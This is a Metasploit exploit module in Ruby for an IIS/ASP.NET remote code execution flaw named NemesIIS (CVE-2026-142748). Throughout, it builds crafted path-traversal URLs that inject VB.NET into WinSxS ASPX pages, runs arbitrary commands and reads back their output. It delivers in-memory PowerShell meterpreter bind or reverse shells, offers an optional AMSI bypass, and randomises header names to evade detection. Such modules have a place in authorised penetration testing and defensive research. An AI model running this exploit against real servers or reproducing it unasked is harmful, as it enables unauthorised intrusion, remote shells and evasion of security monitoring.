# Exploit Title: Microsoft IIS ASP.NET WinSxS (NemesIIS) - Remote Code Execution (Metasploit)
# Google Dork: none
# Date: 2026-12-11
# Exploit Author: Ryan Moore (renmizo)
# Vendor Homepage: https://www.iis.net/
# Software Link: https://www.microsoft.com/en-us/evalcenter/download-windows-server-2025
# Version: IIS 8-10 / ASP.NET Framework 4.x on Windows Server 2012-2025, before the December 2026 .NET Framework updates
# Tested on: Windows Server 2025 (build 26100, IIS 10, .NET Framework 4.8.1, default site)
# CVE : 2026-142748

# encoding: utf-8

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = ExcellentRanking

  # The crafted request path must survive IIS cookieless-session parsing and
  # HTTP.sys normalization byte for byte, so requests go over a raw socket
  # (SSL-aware through the datastore) instead of the high-level HTTP client.
  include Msf::Exploit::Remote::Tcp

  # WinSxS targets verified on clean Server 2025, 2022, and 2016 images.
  DEFAULT_COMPONENTS = [
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3',
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d',
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515',
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f',
    'amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.0_none_620a5da1064dcfc0/Default.aspx',
    'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c',
    'x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22',
  ].freeze

  COMPONENT_RE = /\A(?:x86|amd64)_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_\d+(?:\.\d+){3}_none_[0-9a-f]{16}\z/
  TARGET_RE = /\A(?:x86|amd64|msil)_[a-z0-9._-]{10,200}\/[a-z0-9][a-z0-9._-]{0,80}\.aspx\z/i

  MAX_SEGMENT_LENGTH = 255
  MAX_RESPONSE_BYTES = 65_536
  # IIS rejects requests whose total header size exceeds MaxRequestBytes
  # (16384 by default); the crafted path and standard headers use about 1 KiB.
  MAX_COMMAND_HEADER = 15_000

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'NemesIIS ASP.NET WinSxS Remote Code Execution',
        'Description' => %q{
          This module exploits CVE-2026-142748 (NemesIIS), a code-execution
          flaw in classic ASP.NET Framework on IIS. A crafted URL combines
          legacy path traversal with cookieless-session parsing so that
          Unicode-quoted VB.NET source reaches an ASPX page in WinSxS, where
          ASP.NET compiles it into the page class it generates.

          The injected VB reads the command from a custom request header
          (random plausible name per run by default, configurable through
          HEADER), so it is not bound by the HTTP.sys URL segment limit
          and may contain slashes, quotes, pipes, and percent signs. The
          command runs through
          VB's Shell() function, which uses CreateProcess semantics; this is
          required because ShellExecute-based starts (Process.Start with
          UseShellExecute) mangle long or quote-bearing argument strings, and
          WScript.Shell hangs on hosts with Windows Script Host disabled.
          Concatenation is avoided in the injected source because a raw
          ampersand in the URL segment breaks the cookieless query smuggling.

          The selected payload is embedded in the command header as an encoded
          PowerShell command (a staged meterpreter stager is only a few
          hundred bytes, so this stays well under the IIS header limit),
          executed by the powershell.exe whose bitness matches the payload
          (Server 2016 through 2025 are x64 only), and runs in memory, so
          nothing is written to disk and no payload listener is needed. Both
          bind and reverse TCP payloads are supported; bind needs no outbound
          connectivity from the target, while reverse requires egress to
          LHOST:LPORT. Tested on the default IIS site of clean Server 2016,
          2022, and 2025 evaluation images and on a hardened lab host with
          WSH disabled.

          Running the module only performs the check by default; set MODE to
          command to run CMD and return its output, or MODE to payload to
          deliver the selected payload. Command mode redirects the command's
          output to a temp file through cmd.exe and reads it back with a
          second request, so it works with Windows Script Host disabled and
          without a payload or listener.
        },
        'Author' => [ 'renmizo' ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-142748'],
          ['URL', 'https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748'],
          ['URL', 'https://www.slcyber.io/research/nemesiis-writeup'],
          ['URL', 'https://www.slcyber.io/research/nemesiis'],
          ['URL', 'https://www.vulncheck.com/blog/cve-2026-142748-nemesiis'],
          ['URL', 'https://github.com/dinosn/CVE-2026-142748'],
          ['URL', 'https://github.com/Lulztigre/nemesiis-CVE-2026-142748'],
        ],
        'DisclosureDate' => '2026-12-08',
        'Platform' => 'win',
        'Arch' => [ARCH_X86, ARCH_X64],
        'Targets' => [
          [
            'Windows', {
              'Arch' => [ARCH_X86, ARCH_X64],
              'DefaultOptions' => { 'PAYLOAD' => 'windows/meterpreter/bind_tcp' }
            }
          ],
        ],
        'DefaultTarget' => 0,
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptAddressRange.new('RHOSTS', [true, 'The target host(s)', nil]),
        OptString.new('WINSXS_COMPONENT', [false, 'WinSxS component directory (e.g. x86_netfx4-aspnet_webadmin_...) or component/page.aspx path; auto-detected when unset']),
        OptString.new('TARGETURI', [true, 'Base path of the target IIS application', '/']),
        OptInt.new('TIMEOUT', [true, 'Seconds to wait for each target HTTP response', 20]),
        OptString.new('HEADER', [false, 'Set a custom header or "random" for a fresh name each run', 'random']),
        OptEnum.new('MODE', [true, 'Set mode to check, command, or payload', 'check', ['check', 'command', 'payload']]),
        OptString.new('CMD', [false, 'Command to execute on target and return output (requires MODE command)', 'whoami']),
      ]
    )

    register_advanced_options(
      [
        OptBool.new('AMSIBYPASS', [false, 'Prepend a PowerShell AMSI bypass to the payload', false]),
      ]
    )
  end

  # Check and command modes never need a payload handler; payload mode keeps
  # the user's explicit DisablePayloadHandler choice but restores the default
  # otherwise.
  def setup
    if %w[check command].include?(datastore['MODE'])
      datastore['DisablePayloadHandler'] = true
    elsif datastore.default?('DisablePayloadHandler')
      datastore['DisablePayloadHandler'] = false
    end
    super
  end

  def check
    @component = resolve_component

    if @component.nil?
      return CheckCode::Unknown('No code-execution marker from the tested WinSxS components (patched, filtered, or an untested configuration)')
    end

    CheckCode::Vulnerable("VB code execution confirmed through #{@component}")
  rescue ::ArgumentError => e
    CheckCode::Unknown(e.message)
  rescue Rex::ConnectionError, Timeout::Error, ::Errno::EPIPE, ::EOFError => e
    CheckCode::Unknown("Could not obtain a response: #{e.class} #{e}")
  end

  def exploit
    if datastore['MODE'] == 'check'
      result = check
      if @component
        print_good("Check-only run: the target is vulnerable (VB code execution confirmed through #{@component})")
      else
        print_bad("Check-only run: #{result.message}")
      end
      return
    end

    @component = resolve_component
    fail_with(Failure::NotVulnerable, 'No WinSxS component produced a code-execution proof') if @component.nil?

    # Dead hosts and patched/filtered targets must fail here, before the
    # payload is built, so multi-target runs move on instead of stalling on
    # TCP connect timeouts. Auto-detected components were just verified by
    # resolve_component; an explicit WINSXS_COMPONENT gets one probe.
    explicit_component = datastore['WINSXS_COMPONENT'].present?
    if explicit_component && !verify_component(@component)
      fail_with(Failure::NotVulnerable, "No code-execution proof from #{@component}; refusing to continue")
    end

    run_single_command if datastore['MODE'] == 'command'
    deliver_payload if datastore['MODE'] == 'payload'
  rescue ::ArgumentError => e
    fail_with(Failure::BadConfig, e.message)
  end

  # Runs CMD through cmd.exe /c with both streams redirected to a temp file
  # (Shell returns as soon as the process starts, so output cannot be
  # captured inline), then a second request reads the file back into the
  # response body and deletes it. Reading uses System.IO.File so it does not
  # depend on Windows Script Host.
  def run_single_command
    nonce = Rex::Text.rand_text_hex(8)
    temp = "C:\\Windows\\Temp\\#{Rex::Text.rand_text_alpha(8)}.txt"
    print_status("Executing command through #{@component} (command header #{header_name})")

    begin
      send_crafted_request(build_path(vb_payload(:stage)), "cmd.exe /c #{datastore['CMD']} > #{temp} 2>&1")
    rescue Rex::ConnectionError, Timeout::Error, ::Errno::EPIPE, ::EOFError => e
      fail_with(Failure::Unreachable, "Target did not accept the command request: #{e.class} #{e}")
    end

    attempts = 0
    loop do
      attempts += 1
      sleep(1) # the command runs after Shell() returns; give it a moment
      status, _headers, body = send_crafted_request(build_path(vb_payload(:read, nonce)), temp)
      if status == 200 && body.to_s.start_with?(nonce)
        print_good("Command executed; output#{body.length == nonce.length ? ' (empty)' : ''}:")
        print_line(body[nonce.length..-1].to_s)
        return
      end
      raise ::RuntimeError, "read-back returned HTTP #{status} without the proof marker" if attempts >= 5
    rescue Rex::ConnectionError, Timeout::Error, ::Errno::EPIPE, ::EOFError, ::RuntimeError => e
      fail_with(Failure::Unknown, "Command output was not retrieved: #{e.message}. The command may have failed, or #{File.dirname(temp)} is not writable by the app pool identity")
    end
  end

  def deliver_payload
    command = "#{powershell_path} #{build_delivery_args}"
    print_status("Executing VB injection through #{@component} (command header #{header_name})")

    begin
      status, _headers, _body = send_crafted_request(build_path(vb_payload(:stage)), command)
      if status == 200
        print_good('The target accepted the payload; waiting for the session')
        print_status('If no session arrives, real-time antivirus/behavior monitoring may have killed the in-memory payload on the target')
      else
        print_warning("No execution proof in the response (HTTP #{status}); the result is inconclusive")
      end
    rescue Rex::ConnectionError, Timeout::Error, ::Errno::EPIPE, ::EOFError => e
      fail_with(Failure::Unreachable, "Target did not respond to the exploit request: #{e.class} #{e}")
    end
  end

  # --- NemesIIS injection path construction ---

  # The command travels in a custom request header; the URL only carries a
  # constant-sized VB payload plus a unique prefix so each request compiles a
  # fresh page.
  def vb_payload(mode, nonce = '')
    lines = [":\u{201D},1)", '#If P=0', 'End Sub', 'Shared Sub New']
    case mode
    when :probe
      lines += [
        'Dim r=HttpContext.Current.Response',
        "r.Headers(\u{201C}X-Nemesiis\u{201D})=\u{201C}#{nonce}\u{201D}",
        'r.Flush',
        'r.End'
      ]
    when :stage
      lines += [
        'Dim h=HttpContext.Current',
        "Shell(h.Request.Headers(\u{201C}#{header_name}\u{201D}),AppWinStyle.Hide)",
        'h.Response.End'
      ]
    when :read
      lines += [
        'Dim h=HttpContext.Current',
        "h.Response.Write(\u{201C}#{nonce}\u{201D}&System.IO.File.ReadAllText(h.Request.Headers(\u{201C}#{header_name}\u{201D})))",
        "Kill(h.Request.Headers(\u{201C}#{header_name}\u{201D}))",
        'h.Response.End'
      ]
    else
      raise ::ArgumentError, "unknown payload mode #{mode}"
    end
    lines += ['End Sub', 'Sub R(__ctrl)', '#Const P=1', '#EndIf', "'"]
    lines.join("\u{2028}")
  end

  def encode_segment(text)
    text.chars.map do |ch|
      case ch
      when "\u{201C}" then '%E2%80%9C'
      when "\u{201D}" then '%E2%80%9D'
      when "\u{2028}" then '%E2%80%A8'
      when ' ' then '%20'
      when '#' then '%23'
      when '&' then '%26'
      else
        if ch.ord >= 33 && ch.ord < 127 && ch != '/'
          ch
        else
          ch.encode('utf-8').bytes.map { |byte| format('%%%02X', byte) }.join
        end
      end
    end.join
  end

  def build_path(vb, component = @component)
    uniq = Rex::Text.rand_text_alpha(8)
    segment = encode_segment(uniq + vb)
    if (uniq + vb).length > MAX_SEGMENT_LENGTH
      raise ::ArgumentError, "VB payload segment is #{(uniq + vb).length} characters, over the #{MAX_SEGMENT_LENGTH} limit"
    end

    target =
      if component =~ COMPONENT_RE
        "#{component}/default.aspx"
      elsif component =~ TARGET_RE
        component
      else
        raise ::ArgumentError, 'invalid ASP.NET WinSxS target'
      end

    depth = 8
    base = datastore['TARGETURI'].to_s.chomp('/')
    "#{base}/(X(A))/#{segment}#{'/...' * depth}/Windows/WinSxS/#{target}/#{'s' * ((depth + 6) * 3)}/..?#{'\\..' * (depth + 6)}?x"
  end

  # --- Target HTTP transport over a raw socket ---

  def send_crafted_request(path, x_cmd = nil)
    if x_cmd && (x_cmd.include?("\r") || x_cmd.include?("\n"))
      raise ::ArgumentError, 'command header value must be a single line'
    end

    request = +"GET #{path} HTTP/1.1\r\n"
    request << "Host: #{host_header}\r\n"
    request << "User-Agent: Mozilla/5.0 (compatible; Metasploit)\r\n"
    request << "Accept: */*\r\n"
    request << "Connection: close\r\n"
    request << "#{header_name}: #{x_cmd}\r\n" if x_cmd
    request << "\r\n"

    connect
    sock.put(request)
    read_http_response
  ensure
    disconnect
  end

  def host_header
    host = rhost.to_s
    host = "[#{host}]" if host.include?(':')
    default_port = ssl ? 443 : 80
    rport.to_i == default_port ? host : "#{host}:#{rport}"
  end

  def read_http_response
    deadline = Time.now + datastore['TIMEOUT']
    buf = ''.b
    until buf.include?("\r\n\r\n")
      buf << read_more(deadline)
    end

    head, _, rest = buf.partition("\r\n\r\n")
    lines = head.split("\r\n")
    status_match = lines.shift.to_s.match(%r{\AHTTP/\d(?:\.\d)?[ \t]+(\d{3})})
    raise ::RuntimeError, 'malformed HTTP status line' unless status_match

    headers = {}
    lines.each do |line|
      key, value = line.split(':', 2)
      headers[key.to_s.strip.downcase] = value.to_s.strip
    end

    [status_match[1].to_i, headers, read_http_body(rest, headers, deadline)]
  end

  def read_http_body(rest, headers, deadline)
    if headers['transfer-encoding'].to_s.downcase.include?('chunked')
      return read_chunked_body(rest, deadline)
    end

    if headers['content-length']
      want = headers['content-length'].to_i
      raise ::RuntimeError, 'response body exceeds 64 KiB' if want > MAX_RESPONSE_BYTES
      buf = rest.dup
      buf << read_more(deadline) while buf.bytesize < want
      return buf[0, want]
    end

    buf = rest.dup
    loop do
      chunk = sock.get_once(-1, [deadline - Time.now, 0.1].max)
      break if chunk.nil?
      buf << chunk
      raise ::RuntimeError, 'response body exceeds 64 KiB' if buf.bytesize > MAX_RESPONSE_BYTES
    end
    buf
  end

  def read_chunked_body(rest, deadline)
    buf = rest.dup
    body = ''.b
    loop do
      buf << read_more(deadline) until buf.include?("\r\n")
      size_line, _, buf = buf.partition("\r\n")
      size = size_line.split(';', 2).first.to_i(16)
      break if size.zero?

      buf << read_more(deadline) while buf.bytesize < size + 2
      body << buf[0, size]
      buf = buf[(size + 2)..-1] || ''.b
    end
    body
  end

  def read_more(deadline)
    remaining = deadline - Time.now
    raise Timeout::Error, 'timed out waiting for the HTTP response' if remaining <= 0

    chunk = sock.get_once(-1, remaining)
    raise Timeout::Error, 'timed out waiting for the HTTP response' if chunk.nil?

    chunk.b
  end

  # --- Module plumbing ---

  def resolve_component
    component = datastore['WINSXS_COMPONENT'].to_s
    if component.present?
      unless valid_component?(component)
        raise ::ArgumentError, "WINSXS_COMPONENT is not a valid WinSxS target: #{component}"
      end

      return component
    end

    DEFAULT_COMPONENTS.each do |candidate|
      return candidate if verify_component(candidate)
    end
    nil
  end

  def valid_component?(component)
    component =~ COMPONENT_RE || component =~ TARGET_RE ? true : false
  end

  # RFC 7230 token characters; ASP.NET header lookup is case-insensitive. A
  # configured value is used verbatim; the default "random" picks a plausible
  # name per module instance so sweeps and repeat runs do not share one.
  def header_name
    configured = datastore['HEADER'].to_s
    if configured.present? && configured.downcase != 'random'
      unless configured =~ /\A[A-Za-z0-9!#$%&'*+.^_`|~-]+\z/
        raise ::ArgumentError, "HEADER #{configured.inspect} is not a valid HTTP header name"
      end
      return configured
    end
    @random_header_name ||= Rex::Text.rand_text_alphanumeric(8)
  end

  def verify_component(component)
    nonce = Rex::Text.rand_text_hex(8)
    status, headers, _body = send_crafted_request(build_path(vb_payload(:probe, nonce), component))
    status == 200 && headers['x-nemesiis'] == nonce
  rescue Rex::ConnectionError, Timeout::Error
    # Connectivity failures are not "no marker": propagate them so dead hosts
    # fail after one connect timeout instead of one probe per component.
    raise
  rescue ::Errno::EPIPE, ::EOFError, ::RuntimeError
    false
  end

  def build_delivery_args
    names = {
      func_get_proc_address: 'g', func_get_delegate_type: 'd', var_code: 'c',
      var_module: 'm', var_procedure: 'p', var_unsafe_native_methods: 'u',
      var_parameters: 'q', var_return_type: 'r', var_type_builder: 't',
      var_buffer: 'v', var_hthread: 'h', var_opf: 'o'
    }
    names[:b64shellcode] = Rex::Text.encode_base64(payload.encoded)
    # Short identifier names keep the compressed script (and therefore the
    # base64-encoded header) small; the stock generator's random 8-character
    # names bloat every layer of encoding that follows.
    inner = Rex::Powershell::Payload.read_replace_script_template(
      Rex::Powershell::Templates::TEMPLATE_DIR,
      'to_mem_pshreflection.ps1.template',
      names
    ).gsub(/(?<!\r)\n/, "\r\n")
    if datastore['AMSIBYPASS']
      inner = "#{Rex::Powershell::PshMethods.bypass_powershell_protections};#{inner}"
    end
    encoded_inner = Rex::Powershell::Command.encode_script(
      Rex::Powershell::Command.compress_script(inner)
    )
    args = "-e #{encoded_inner}"
    if args.length > MAX_COMMAND_HEADER
      fail_with(
        Failure::BadConfig,
        "Encoded payload is #{args.length} bytes; the command header must stay under #{MAX_COMMAND_HEADER}. " \
        'Use a staged payload such as windows/meterpreter/bind_tcp or windows/meterpreter/reverse_tcp.'
      )
    end
    args
  end

  # Server 2016 through 2025 are x64 only, so the powershell bitness that
  # matches the payload can be invoked directly by path; no re-exec wrapper
  # is needed and the payload stays a single layer of encoding.
  def powershell_path
    if payload_instance.arch.first == ARCH_X64
      'C:\Windows\sysnative\WindowsPowerShell\v1.0\powershell.exe'
    else
      'C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe'
    end
  end
end
